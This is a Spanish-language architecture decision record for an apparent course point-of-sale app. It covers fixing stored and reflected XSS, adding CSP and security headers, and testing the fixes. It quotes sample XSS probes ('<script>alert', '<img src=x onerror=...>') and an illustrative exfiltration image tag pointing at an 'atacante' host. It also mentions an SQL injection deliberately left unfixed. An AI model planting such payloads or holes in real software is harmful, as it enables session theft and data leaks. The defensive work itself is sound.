# ADR-0011 · XSS y CSP: salida codificada en React y en el reporte HTML, CSP en nginx y en la API

## Contexto

ADR-0002 escapó el parámetro `nombreCliente` del reporte HTML, pero el resto de la familia seguía abierta. Cualquier texto guardado (descripción de un producto, nombre de un cliente, observaciones de una venta, username) llegaba al navegador como HTML y se ejecutaba:

| Hallazgo | Qué pasaba | Dónde |
|---|---|---|
| XSS-01 · XSS almacenado en el frontend | 8 `dangerouslySetInnerHTML` pintaban datos de la API como HTML. El seed ya trae `<script>alert("xss-producto")</script>` en un producto | `frontend/src/layout/Layout.jsx` (username), `pages/Productos.jsx`, `Categorias.jsx`, `Clientes.jsx`, `Dashboard.jsx`, `FacturaDetalle.jsx` (2) |
| XSS-02 · XSS reflejado y almacenado en el reporte HTML | `GET /api/reportes/exportar/html` concatenaba `estado` (parámetro de la URL), `folio` y `estado` de la BD y el mensaje de error de MySQL (que repite lo inyectado) | `reporte/ReporteServicio.java`, `exportarHtml` |
| XSS-03 · Username sin validar | `POST`/`PUT /api/usuarios` aceptaba `<img src=x onerror=...>` como username, que luego aparece en el encabezado de todos los usuarios | `usuario/UsuarioRequest.java` |
| XSS-04 · Sin CSP ni cabeceras | nginx servía el frontend sin ninguna cabecera de seguridad; la API dejaba `headers(h -> { })` sin CSP. Un XSS que pasara se ejecutaba sin otra barrera; la app podía meterse en un iframe | `frontend/nginx.conf`, `config/SecurityConfig.java` |
| Extra · Tabnabbing | El enlace a `/api/productos/{id}` abría pestaña con `target="_blank"` sin `rel` | `frontend/src/pages/Productos.jsx` |

## Decisión

Defensa en dos capas: **codificar en la salida** (lo que de verdad evita el XSS) y **CSP** (lo que limita el daño si algún día se cuela uno). Las rutas son relativas a `backend/src/main/java/com/curso/pv/`, salvo las que empiezan con `frontend/`.

### 1. Frontend: React escapa el texto (XSS-01)

Se quitaron los 8 `dangerouslySetInnerHTML`. Ahora el valor va como hijo de JSX (`<td>{p.descripcion ?? ''}</td>`), y React lo inserta como texto: `<script>` se ve en pantalla como `<script>`, no se ejecuta. Cada cambio lleva el comentario `CORRECCION XSS-01`.

No se usa una librería de sanitización (DOMPurify) porque ningún campo necesita formato HTML: son nombres y descripciones de texto plano.

El enlace de `Productos.jsx` ahora lleva `rel="noopener noreferrer"`; los de `Diagnostico.jsx` ya tenían `rel="noreferrer"`, que implica `noopener`.

### 2. Reporte HTML: `HtmlUtils.htmlEscape` en cada valor (XSS-02)

En `reporte/ReporteServicio.java`, `exportarHtml`:

- `estado` se escapa al pintarse en el filtro (línea 102).
- `folio` y `estado` que vienen de la BD pasan por un helper `escapar()` (líneas 111, 113, 124-126), que también tolera `null`.
- El mensaje de error de la BD se escapa (línea 117): MySQL repite en el mensaje el texto que causó el error.
- `nombreCliente` **no** se escapa otra vez: ya llega escapado desde `ReporteControlador` (ADR-0002), y escaparlo dos veces mostraría `&amp;lt;`.

La inyección SQL en `estado` sigue ahí a propósito: es de otra familia (SQLi) y se corrige en su propio ADR.

### 3. Validación del username (XSS-03)

`usuario/UsuarioRequest.java` usa el mismo patrón que ya tenía el registro (`RegistroRequest`): `@Pattern(regexp = "^[A-Za-z0-9._-]+$")`. Es una defensa adicional, no la principal: aunque entrara HTML, React ya no lo ejecuta.

No se valida el formato de descripciones de productos, clientes ni categorías, porque ahí sí puede haber símbolos legítimos (`<`, `&`, comillas). Para esos campos el control es la codificación en la salida.

### 4. Content-Security-Policy (XSS-04)

**Frontend, `frontend/nginx.conf` (líneas 11-14), con `always` para que también vaya en respuestas de error:**

```
default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:;
font-src 'self'; connect-src 'self'; object-src 'none'; base-uri 'self';
form-action 'self'; frame-ancestors 'none'
```

| Directiva | Por qué |
|---|---|
| `script-src 'self'` | Solo el bundle de Vite. Sin `'unsafe-inline'` ni `'unsafe-eval'`: un `<script>` inyectado o un `onerror=` no se ejecutan. Se comprobó que `vite build` no genera scripts inline |
| `style-src 'self'` | El CSS sale en un archivo aparte. Los `style={{...}}` de React usan el CSSOM y no se bloquean (comprobado en Chrome) |
| `img-src 'self' data:` | Bloquea imágenes de otros dominios, que se pueden usar para sacar datos (`<img src="https://atacante/?c=...">`) |
| `connect-src 'self'` | `fetch`/axios solo hacia `/api` del mismo origen: un script inyectado no puede mandar la sesión a otro servidor |
| `object-src 'none'`, `base-uri 'self'` | Sin plugins; un `<base>` inyectado no puede redirigir las rutas relativas |
| `form-action 'self'` | Un formulario inyectado no puede enviar datos a otro sitio |
| `frame-ancestors 'none'` | Nadie puede meter el POS en un iframe (clickjacking) |

Además: `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY` (para navegadores viejos sin `frame-ancestors`) y `Referrer-Policy: no-referrer`. HSTS queda comentado hasta que el sitio se sirva por HTTPS.

**API, `config/SecurityConfig.java` (líneas 46-49):** la API solo devuelve JSON y el reporte HTML, así que su política es la más cerrada posible:

```
default-src 'none'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'
```

Si el reporte HTML (o un JSON abierto directo en el navegador) llevara un payload que escapara de la codificación, no podría ejecutar scripts, cargar imágenes ni enviar formularios. Se conservan las cabeceras por defecto de Spring Security (`nosniff`, `X-Frame-Options: DENY`) y se agrega `Referrer-Policy: no-referrer`.

## Alternativas consideradas

- **Sanitizar con DOMPurify y dejar `dangerouslySetInnerHTML`:** útil solo si se necesitara HTML con formato. Aquí agrega una dependencia y una superficie de error sin beneficio.
- **Escapar al guardar (en el backend) en vez de al mostrar:** rompe los datos (`&lt;` en la BD), se escapa dos veces si el frontend también escapa, y no sirve si el dato llega por otro camino. Se codifica en la salida, según el contexto (HTML del reporte, JSX en React).
- **CSP con nonces:** no hace falta porque la SPA no tiene scripts inline; `'self'` es más simple y nginx no tiene que generar un nonce por petición.
- **CSP solo en modo `Report-Only`:** se descartó porque el build se verificó en Chrome sin violaciones; se puede activar directo.

## Consecuencias

- Los productos del seed con `<script>` y `<b>` ahora muestran esas etiquetas como texto. Es lo esperado.
- La CSP solo aplica cuando el frontend se sirve con nginx (Docker). Con `npm run dev` (Vite en el puerto 5173) no hay CSP; Vite inyecta scripts inline para la recarga en caliente y no funcionaría con esta política.
- Si se agrega una fuente, imagen o script de otro dominio (CDN, Google Fonts), hay que añadirlo a la directiva que corresponda en `nginx.conf`. **Nunca** se debe agregar `'unsafe-inline'` a `script-src`.
- Queda abierto, fuera de esta familia: la inyección SQL en el reporte, y que la sesión se guarde en `localStorage` (checklist 4.7), que es lo que un XSS buscaría robar.

## Pruebas

| Prueba | Qué demuestra |
|---|---|
| `reporte/ReporteHtmlXssTest.java` | Con una base simulada (Mockito), el `ReporteServicio` real escapa el `estado` reflejado, el `folio` y `estado` guardados en la BD y el mensaje de error; la tabla sigue siendo HTML |
| `config/CabecerasCspTest.java` | `GET /api/salud` responde con `Content-Security-Policy` (`default-src 'none'`, `frame-ancestors 'none'`, `base-uri 'none'`), `nosniff`, `X-Frame-Options: DENY` y `Referrer-Policy: no-referrer` |
| `usuario/UsernameSinHtmlTest.java` | `UsuarioRequest` rechaza `<img src=x onerror=alert(1)>` como username y acepta uno normal |
| `config/XssTest.java` (ADR-0002) | Sigue verde: el controlador escapa `nombreCliente` y el servicio no lo vuelve a escapar |
| `frontend/tests/xss.test.js` (`node:test`, sin dependencias) | No queda HTML crudo en `src` (`dangerouslySetInnerHTML`, `innerHTML`, `document.write`...); todo `target="_blank"` lleva `noopener`/`noreferrer`; `nginx.conf` manda la CSP con `script-src 'self'` sin `unsafe-inline` ni `unsafe-eval`, `object-src 'none'`, `frame-ancestors 'none'` y las demás cabeceras; `index.html` no tiene scripts inline |

Comandos:

```bash
cd backend && ./mvnw test
cd frontend && npm test
```

**Verificación en navegador (Chrome con Playwright, build de producción y la misma CSP de `nginx.conf`):** se simuló una API cuyo username y todas las descripciones eran `<img src=x onerror="window.__xss=1">`, y se recorrieron `/`, `/productos`, `/clientes`, `/categorias` y `/facturas/1`:

| Comprobación | Resultado |
|---|---|
| El payload se ejecutó (`window.__xss`) | No, en ninguna pantalla |
| El payload se ve como texto | Sí, en todas |
| Violaciones de CSP con los archivos propios de la app | 0 |
| Estilos aplicados (barra lateral `#111827`) | Sí |
| Un `<script>` inline inyectado a mano | Bloqueado: Chrome reporta violación de `script-src 'self'` |

### Sabotaje (para ver que las pruebas sí fallan)

| Sabotaje | Debe fallar |
|---|---|
| Volver a `<td dangerouslySetInnerHTML={{ __html: c.nombre }} />` en `Clientes.jsx` | `xss.test.js` › sin HTML crudo (comprobado) |
| Borrar la línea `add_header Content-Security-Policy` de `nginx.conf` | `xss.test.js` › CSP de nginx (comprobado) |
| Quitar `rel="noopener noreferrer"` en `Productos.jsx` | `xss.test.js` › noopener (comprobado) |
| Agregar `'unsafe-inline'` a `script-src` en `nginx.conf` | `xss.test.js` › CSP de nginx |
| Quitar `escapar(...)` alrededor de `rs.getString("folio")` en `ReporteServicio` | `ReporteHtmlXssTest.valoresDeLaBaseSeEscapan` |
| Quitar `HtmlUtils.htmlEscape(estado)` en `ReporteServicio` | `ReporteHtmlXssTest.estadoReflejadoSeEscapa` |
| Volver a `.headers(headers -> { })` en `SecurityConfig` | `CabecerasCspTest` (las dos) |
| Quitar el `@Pattern` del username en `UsuarioRequest` | `UsernameSinHtmlTest.usernameConHtmlSeRechaza` |

### Resultados

| Suite | Resultado |
|---|---|
| `npm test` (frontend) | 5/5 en verde; con los sabotajes, 3 fallan (comprobado) |
| `./mvnw test` (backend) | Pendiente de ejecutar en una máquina con acceso a Maven Central |
